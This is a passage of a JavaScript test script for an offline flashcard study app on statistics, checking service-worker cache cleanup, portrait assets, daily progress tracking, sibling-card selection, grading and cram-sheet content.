  const self = { SITE_CACHE: siteCache, addEventListener: (t, f) => { handlers[t] = f; }, clients: { claim: () => Promise.resolve() } };
  const caches = { keys: () => Promise.resolve(keys), delete: k => { deleted.push(k); return Promise.resolve(true); } };
  require("vm").runInNewContext(sw, { self, caches, URL, fetch: () => Promise.reject(new Error("offline")) });
  let wait = null;
  handlers.activate({ waitUntil: p => { wait = p; } });
  await wait;
  return deleted.sort().join(",");
}
const swChecks = (async () => {
  const own = (sw.match(/self\.SITE_CACHE \|\| "([\w-]+)"/) || [])[1];
  ok("sw: this site deletes only its own older caches",
    await swDeletes(undefined) === ["swipe-cards-v15", "swipe-cards-v16"].filter(k => k !== own).join(","));
  ok("sw: another site deletes only its own older caches", await swDeletes("id-swipe-cards-v2") === "id-swipe-cards-v1");
})();

// portraits: every file in img/ is cached offline, each at most 30 KB (改善規劃.md cost check), and every
// voice in a deck points at one of them, carries a sourced quote and a text for a 危險 streak
{
  const fs = require("fs"), path = require("path");
  const listed = [...sw.match(/const PORTRAITS = \[([^\]]*)\]/)[1].matchAll(/"([\w-]+)"/g)].map(m => `img/${m[1]}.webp`).sort();
  const files = fs.readdirSync(path.join(__dirname, "img")).map(f => `img/${f}`).sort();
  ok("portraits: sw.js list matches img/", JSON.stringify(listed) === JSON.stringify(files));
  ok("portraits: each at most 30 KB", files.every(f => fs.statSync(path.join(__dirname, f)).size <= 30 * 1024));
  for (const deck of ["cards.json", "cards-theory.json"]) {
    const doc = JSON.parse(fs.readFileSync(path.join(__dirname, deck), "utf8")), vs = Object.values(doc.voices || {});
    ok(`voices: ${deck} has voices`, vs.length > 0);
    ok(`voices: ${deck} portraits exist`, vs.every(v => files.includes(v.img)));
    ok(`voices: ${deck} quotes carry text, translation and source`, vs.every(v => v.quote && v.quote.text && v.quote.zh && v.quote.src));
    ok(`voices: ${deck} streak advice present`, vs.every(v => v.streak));
    ok(`voices: ${deck} portraits listed in sources`, vs.every(v => (doc.sources || []).some(s => (s.name || "").includes(v.name) && /^https:\/\/commons\.wikimedia\.org\//.test(s.url || ""))));
  }
}

// growth: one point per local day; first attempt per card that day; known/seen carry over
{
  const at = (d, h) => new Date(2026, 9, d, h).getTime();
  const g = E.growth({
    a: { log: [[at(14, 9), 0, 0], [at(14, 10), 1, 0], [at(16, 9), 1, 1]] },
    b: { log: [[at(14, 11), 1, 1, 1, "B"]] },
    c: { log: [[at(16, 10), 0, 0]] },
    d: { log: [] },
  });
  ok("growth: a point per day with attempts", g.length === 2 && g[0].day === "2026-10-14" && g[1].day === "2026-10-16");
  ok("growth: same-day retry does not lift the rate", g[0].n === 2 && g[0].right === 1 && g[0].pct === 50);
  ok("growth: known uses the latest answer by day's end", g[0].known === 2 && g[0].seen === 2);
  ok("growth: earlier cards carry over to later days", g[1].n === 2 && g[1].known === 2 && g[1].seen === 3);
  ok("growth: no attempts, no points", E.growth({}).length === 0);
}

// sibling: a missed card's stand-in on the same idea (2026-11-06 decision)
{
  const m = (id, concept, level, format, label = "D2") => ({ id, concept, level, format, label });
  const miss = m("x", "眾數", 1, "flip");
  const pool = [miss, m("same", "眾數", 1, "flip"), m("harder", "眾數", 2, "flip"), m("other", "中位數", 1, "flip"),
                m("otherHard", "中位數", 2, "flip"), m("far", "全距", 1, "flip", "D3")];
  const first = (p, prog = {}, ex = []) => (E.sibling(miss, p, prog, ex, () => 0) || {}).id;
  ok("sibling: same concept at another level first", first(pool) === "harder");
  ok("sibling: same concept at the same level next", first(pool, {}, ["harder"]) === "same");
  ok("sibling: then same label, same level and format", first(pool, {}, ["harder", "same"]) === "other");
  ok("sibling: never another label or level outside the concept", first(pool, {}, ["harder", "same", "other"]) === undefined);
  ok("sibling: never the card itself", first([miss]) === undefined);
  ok("sibling: no concept falls back to the label", E.sibling(m("y", undefined, 1, "flip"), pool, {}, ["x"], () => 0).id === "same");
  const seen = { harder: { log: [[5, 1]] } }, two = [miss, m("harder", "眾數", 2, "flip"), m("mc", "眾數", 1, "mc")];
  ok("sibling: unseen before answered", first(two, seen) === "mc");
  ok("sibling: answered longest ago among the seen", first(two, { ...seen, mc: { log: [[9, 1]] } }) === "harder");
  ok("sibling: truefalse is the same format as mc", E.sibling(m("t", undefined, 1, "truefalse"), [m("k", undefined, 1, "mc")], {}, [], () => 0).id === "k");
}

console.log(`${fails} failed`);
const tf = { format: "truefalse", answer: ["O"], choices: [["O", "正確"], ["X", "錯誤"]] };
ok("truefalse: right pick", E.grade(tf, "O") === 1);
ok("truefalse: wrong pick", E.grade(tf, "X") === 0);
const moved = E.applyRenames({ progress: { a: { box: 3 }, keep: { box: 1 } }, essays: { a: ["x"] } }, { a: "b", gone: null });
ok("rename: progress follows", moved.progress.b.box === 3 && !moved.progress.a && moved.essays.b[0] === "x");
ok("rename: newer progress wins", E.applyRenames({ progress: { a: { box: 3 }, b: { box: 1 } } }, { a: "b" }).progress.b.box === 1);
swChecks.then(() => process.exit(fails ? 1 : 0));

// cram list: priority ideas first, missed before solid, no advanced or essay cards, capped
{
  const mk = (id, concept, level, extra = {}) => ({ id, concept, level, format: "num", num: { value: 1 }, ...extra });
  const cards = [mk("a", "其他", 1), mk("b", "標準差", 2), mk("c", "標準差", 2), mk("d", "標準差", 3), mk("e", "標準差", 2, { format: "essay" }), mk("f", "箱形圖", 2)];
  const progress = { b: { log: [[1, true]] }, c: { log: [[1, false]] } };
  const ids = E.sprintList(cards, progress, ["箱形圖", "標準差"]).map(c => c.id).join("");
  ok("sprint: priority idea first, missed before solid, advanced/essay out, rest last", ids === "fcba");
  ok("sprint: capped", E.sprintList(Array.from({ length: 200 }, (_, i) => mk("x" + i, "標準差", 1)), {}, []).length === 60);
}
{
  // The cram sheet draws one picture and shows one hook per formula concept; a concept without them would
  // show up as a bare card the night before the exam.
  const fs = require("fs"), page = fs.readFileSync(require("path").join(__dirname, "index.html"), "utf8");
  const memos = JSON.parse(fs.readFileSync(require("path").join(__dirname, "cards.json"), "utf8")).memos || {};
  const noArt = Object.keys(memos).filter(k => !page.includes(`  "${k}": \`<svg`));
  ok("memo sheet: every formula concept has a picture" + (noArt.length ? ` (missing ${noArt.join(", ")})` : ""), noArt.length === 0);
  const noHook = Object.keys(memos).filter(k => !(memos[k].hook || "").trim());
  ok("memo sheet: every formula concept has a one-line hook" + (noHook.length ? ` (missing ${noHook.join(", ")})` : ""), noHook.length === 0);
  ok("memo sheet: every picture belongs to a concept", [...page.matchAll(/^  "([^"]+)": `<svg/gm)].every(m => memos[m[1]]));
  // Theory and research cram cards: a learner must see whether a card is a prediction or a deck explanation,
  // and a picture key must exist in the page.
  const cram = JSON.parse(fs.readFileSync(require("path").join(__dirname, "cram.json"), "utf8")).decks;
  const all = Object.values(cram).flatMap(d => d.cards);
  ok("cram sheet: theory and research decks both have cards", !!cram.theory && !!cram.research && cram.theory.cards.length > 0 && cram.research.cards.length > 0);
  ok("cram sheet: every card names its basis", all.every(c => ["AI 推論", "題庫解說", "助教導讀"].includes(c.src)));
  ok("cram sheet: every card has a hook, swaps and a skeleton", all.every(c => c.hook && c.swaps.length && c.skel.length));
  ok("cram sheet: every picture key exists in the page", all.every(c => !c.art || page.includes(`  ${c.art}: \`<svg`)));
  ok("cram sheet: cram.json is cached offline", /"cram\.json"/.test(fs.readFileSync(require("path").join(__dirname, "sw.js"), "utf8")));
}

// service worker: cache writes must be handed to event.waitUntil, or the worker can be stopped before
// the copy is stored and the offline cache stays one deploy behind
{
  const sw = require("fs").readFileSync(require("path").join(__dirname, "sw.js"), "utf8");
  ok("sw.js: every cache.put sits inside event.waitUntil", (sw.match(/cache\.put\(/g) || []).length === (sw.match(/event\.waitUntil\(caches\.open\(CACHE\)\.then\(cache => cache\.put\(/g) || []).length);
}
